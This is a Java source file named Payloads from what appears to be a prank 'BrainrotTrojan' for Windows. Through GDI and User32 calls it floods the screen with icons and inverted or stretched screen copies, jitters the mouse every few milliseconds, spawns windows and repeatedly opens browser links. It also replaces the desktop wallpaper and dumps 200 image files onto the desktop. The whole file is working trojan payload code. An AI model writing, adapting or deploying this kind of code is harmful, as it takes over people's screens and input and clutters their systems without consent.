import java.awt.Dimension;
import java.awt.MouseInfo;
import java.awt.Point;
import java.awt.Robot;
import java.awt.Toolkit;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.nio.file.StandardOpenOption;
import java.util.ArrayList;
import java.util.List;
import java.util.Random;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;

import javax.swing.filechooser.FileSystemView;

import com.sun.jna.Native;
import com.sun.jna.platform.win32.WinDef.HDC;
import com.sun.jna.platform.win32.WinDef.HICON;
import com.sun.jna.platform.win32.WinDef.HWND;

import io.github.classgraph.ClassGraph;
import io.github.classgraph.Resource;
import io.github.classgraph.ScanResult;
import winapi.Gdi32;
import winapi.TernaryRasterOperations;
import winapi.User32;
import winapi.WinConstants;

public class Payloads {
	
	public static int zoomX;
	public static int zoomY;
	
	public static ScheduledExecutorService ESIScheduler;
	public static ScheduledExecutorService mouseScheduler;
	public static ScheduledExecutorService BrainrotBombScheduler;
	public static ScheduledExecutorService searchScheduler;
	public static boolean GlitchesPhase2;
	
	public static int FilesOnDesktop = 200;
	
	public static void IconGenerator() {
		// Draw some cool icons on the screen
		ScheduledExecutorService scheduler = Executors.newScheduledThreadPool(2);
		
		HICON errorIcon = User32.INSTANCE.LoadIconW(null, WinConstants.IDI_HAND);
		HICON warningIcon = User32.INSTANCE.LoadIconW(null, WinConstants.IDI_EXCLAMATION);
		
		HWND desktop = User32.INSTANCE.GetDesktopWindow();
		HDC hdc = User32.INSTANCE.GetWindowDC(desktop);
		
		Gdi32.INSTANCE.SetBkMode(hdc, 1);
		Random r = new Random();
		
		Dimension screenSize = Toolkit.getDefaultToolkit().getScreenSize();
		
		scheduler.scheduleAtFixedRate(() -> {
			int i = r.nextInt(2);
			int x = r.nextInt(screenSize.width);
			int y = r.nextInt(screenSize.height);
			User32.INSTANCE.DrawIconEx(hdc,x,y,i == 0 ? errorIcon : warningIcon,32,32,0,null,0x0003);
			
			Point cursorPoint = MouseInfo.getPointerInfo().getLocation();
			int cursorX = cursorPoint.x;
			int cursorY = cursorPoint.y;
			User32.INSTANCE.DrawIconEx(hdc,cursorX,cursorY,i == 0 ? errorIcon : warningIcon,32,32,0,null,0x0003);
			
			
		}, 0, 10, TimeUnit.MILLISECONDS);
		
		scheduler.scheduleAtFixedRate(() ->{
			int x = r.nextInt(screenSize.width);
			int y = r.nextInt(screenSize.height);
			
			try (ScanResult scan = new ClassGraph().acceptPaths("ico").scan()) {
				List<Resource> resources = scan.getAllResources();
				
				Resource res = resources.get(0);
				
				InputStream in = Main.class.getResourceAsStream("/" + res.getPath());
				
				String path = Main.class.getResource("/" + res.getPath()).getPath();
				path = path.substring(1);
				
				try {
					Path temp = Files.createTempFile("icon", ".ico");
					Files.copy(in, temp, StandardCopyOption.REPLACE_EXISTING);
					HICON icon = (HICON) User32.INSTANCE.LoadImage(null, temp.toString(), WinConstants.IMAGE_ICON, 128, 128, WinConstants.LR_LOADFROMFILE);
					User32.INSTANCE.DrawIconEx(hdc, x, y, icon, r.nextInt(128,400), r.nextInt(128,400), 0, null, WinConstants.DI_NORMAL);
				} catch (Throwable e) {
					e.printStackTrace();
				}
			}

		}, 0, 100, TimeUnit.MILLISECONDS);
	}
	
	public static void ScreenGlitches() {
		ScheduledExecutorService scheduler = Executors.newScheduledThreadPool(1);
		
		HWND desktop = User32.INSTANCE.GetDesktopWindow();
		HDC hdc = User32.INSTANCE.GetWindowDC(desktop);
		
		Gdi32.INSTANCE.SetBkMode(hdc, 1);
		Random r = new Random();
		
		Dimension screen = Toolkit.getDefaultToolkit().getScreenSize();
		int x = Math.max(1, screen.width);
		int y = Math.max(1, screen.height);
		
		zoomX = screen.width;
		zoomY = screen.height;
        
		scheduler.scheduleAtFixedRate(() -> {
			int posX = r.nextInt(x);
			int posY = r.nextInt(y);
			
			// just random shit to fuck the screen (i lowk dont really really know what i wrote here)
			Gdi32.INSTANCE.StretchBlt(hdc, x, 0, -x, y, hdc, 0, 0, x, y, TernaryRasterOperations.NOTSRCCOPY.getValue());
			Gdi32.INSTANCE.StretchBlt(hdc, 25, 25, posX - 50, posY - 50, hdc, 0, 0, x, y, TernaryRasterOperations.SRCCOPY.getValue());
			if (GlitchesPhase2) {
				Gdi32.INSTANCE.StretchBlt(hdc, 25, 25, posX - 20, posY - 20, hdc, 0, 0, x, y, TernaryRasterOperations.SRCCOPY.getValue());
				Gdi32.INSTANCE.StretchBlt(hdc, -25, -25, posX - 20, posY - 20, hdc, 0, 0, x, y, TernaryRasterOperations.NOTSRCERASE.getValue());
				Gdi32.INSTANCE.StretchBlt(hdc, posX, posY, x, y, hdc, 0, 0, x, y, TernaryRasterOperations.NOTSRCERASE.getValue());				
			}
			
			if (Math.abs(zoomX) < 308) {
				zoomX = screen.width;
				zoomY = screen.height;
			}
		}, 0, 250, TimeUnit.MILLISECONDS);
	}
	
	public static void EarlyScreenInvert() {
		ESIScheduler = Executors.newSingleThreadScheduledExecutor();
		Random random = new Random();

		// some generated ai code rh because im dumb af
		Runnable task = new Runnable() {
		    @Override
		    public void run() {
		        try {
					new ScreenBlink();
				} catch (Exception e) {
					e.printStackTrace();
				}
		        int delay = random.nextInt(4000);

		        ESIScheduler.schedule(this, delay, TimeUnit.MILLISECONDS);
		    }
		};

		ESIScheduler.schedule(task, 0, TimeUnit.MILLISECONDS);
	}
	
	public static void SixSevenExplosion() {
		ScheduledExecutorService cycle = Executors.newSingleThreadScheduledExecutor();
		ScheduledExecutorService explosion = Executors.newSingleThreadScheduledExecutor();

		cycle.scheduleAtFixedRate(() -> {

		    ScheduledFuture<?> future = explosion.scheduleAtFixedRate(() -> {
		        new SixSeven();
		    }, 0, 15, TimeUnit.MILLISECONDS);

		    cycle.schedule(() -> future.cancel(false),
		                   5, TimeUnit.SECONDS);

		}, 0, 40, TimeUnit.SECONDS);
		
	}
	
	public static void CrazyMouse() throws Exception {
		Robot robot = new Robot();
		Random r = new Random();
		
		int range = 1;
		
		mouseScheduler = Executors.newSingleThreadScheduledExecutor();
		mouseScheduler.scheduleAtFixedRate(() -> {
			Point p = MouseInfo.getPointerInfo().getLocation();
			int x = r.nextInt(p.x - range, p.x + range + 1);
			int y = r.nextInt(p.y - range, p.y + range + 1);
			robot.mouseMove(x, y);
		}, 0, 3, TimeUnit.MILLISECONDS);
	}
	
	// THIS RIGHT HERE IS ->THE FUNCTION<-
	public static void BrainrotBomb() {
		BrainrotBombScheduler = Executors.newSingleThreadScheduledExecutor();
		BrainrotBombScheduler.scheduleAtFixedRate(()->{
			new Window();
		}, 0, 5000, TimeUnit.MILLISECONDS);
	}
	
	public static void SearchTimer() {
		searchScheduler = Executors.newScheduledThreadPool(1);
		Random r = new Random();
		
		searchScheduler.scheduleAtFixedRate(() -> {
			String[] urls = {
					"https://www.youtube.com/watch?v=L7ejl_Hj3A8",
					"https://www.google.com/search?sxsrf=APpeQntH_GTuYRpoC1a0o-s8Bgeb_PEWYw:1784691133090&udm=2&q=tung+tung+tung+sahur",
					"https://www.google.com/search?q=scp+067&udm=2&sxsrf=APpeQnupusi6BQKCUN6DaLFPFdhU2NXEMw%3A1784691134904",
					"https://www.youtube.com/@kidenzz",
			};
			ProcessBuilder p = new ProcessBuilder("cmd.exe", "/c", "start", urls[r.nextInt(urls.length)]);
			try {
				p.start();
			} catch (IOException e) {
				e.printStackTrace();
			}
		}, 20, 20, TimeUnit.SECONDS);
	}
	
	public static File msgbox;
	public static List<File> allImages;
	public static File[] imageArray;
	
	public static void DestroyDesktop() throws Exception {
		File wallpaper = extractResource("/wallpaper.jpg", "wallpaper", ".jpg");
		
		// save current wallpaper
		char[] pathBuffer = new char[WinConstants.MAX_PATH];
		User32.INSTANCE.SystemParametersInfoW(WinConstants.SPI_GETDESKWALLPAPER, pathBuffer.length, pathBuffer, 0);
		
		String wallpaperPath = Native.toString(pathBuffer);
		
		if (wallpaperPath != null && !wallpaperPath.isEmpty()) {
		    File origin = new File(wallpaperPath);

		    // find original extension
		    String extension = "";
		    int i = wallpaperPath.lastIndexOf('.');
		    if (i > 0) {
		        extension = wallpaperPath.substring(i);
		    } else {
		        extension = ".jpg"; // Fallback
		    }

		    File destination = new File(System.getenv("APPDATA"), "BrainrotTrojan/wallpaper" + extension);

		    try {
		        destination.getParentFile().mkdirs();
		        if (origin.exists()) {
		        	Files.copy(origin.toPath(), destination.toPath(), StandardCopyOption.REPLACE_EXISTING);
		        }
		    } catch (Exception e) {
		        e.printStackTrace();
		    }
		}
		
		// set new wallpaper
        User32.INSTANCE.SystemParametersInfoW(WinConstants.SPI_SETDESKWALLPAPER, 0, wallpaper.getAbsolutePath(), 0x01 | 0x02);

        List<Resource> images;
        try (ScanResult scan = new ClassGraph().acceptPaths("brainrots").scan()) {
        	images = scan.getAllResources().stream().toList();
        }
        
        Random r = new Random();
        
        File desktop = FileSystemView.getFileSystemView().getHomeDirectory();
        String desktopPath = desktop.getPath();
        
        allImages = new ArrayList<>();
        
        System.out.println(images.isEmpty());
        
        for (int i = 0; i < FilesOnDesktop; i++) {
        	Resource resource = images.get(r.nextInt(images.size()));
        	String path = "/" + resource.getPath();
        	String extension = path.substring(path.lastIndexOf("."));
        	File extracted = extractResource(path, "img", extension);
        	File copyFile = new File(desktopPath + "/" + i + extracted.getName());
        	
        	Files.copy(extracted.toPath(), copyFile.toPath(), StandardCopyOption.REPLACE_EXISTING);
        	allImages.add(copyFile);
        	
        	Files.write(Main.logPath, List.of(copyFile.toPath().toString()), StandardOpenOption.CREATE,StandardOpenOption.APPEND);
        }
        
        imageArray = allImages.toArray(new File[0]);
	}
	
	public static File extractResource(String resourceName, String fileName, String type) throws Exception {
		InputStream in = Main.class.getResourceAsStream(resourceName);
	    File temp = File.createTempFile(fileName, type);
	    temp.deleteOnExit();
	    
	    Files.copy(in, temp.toPath(), StandardCopyOption.REPLACE_EXISTING);
	    return temp;
	}

}
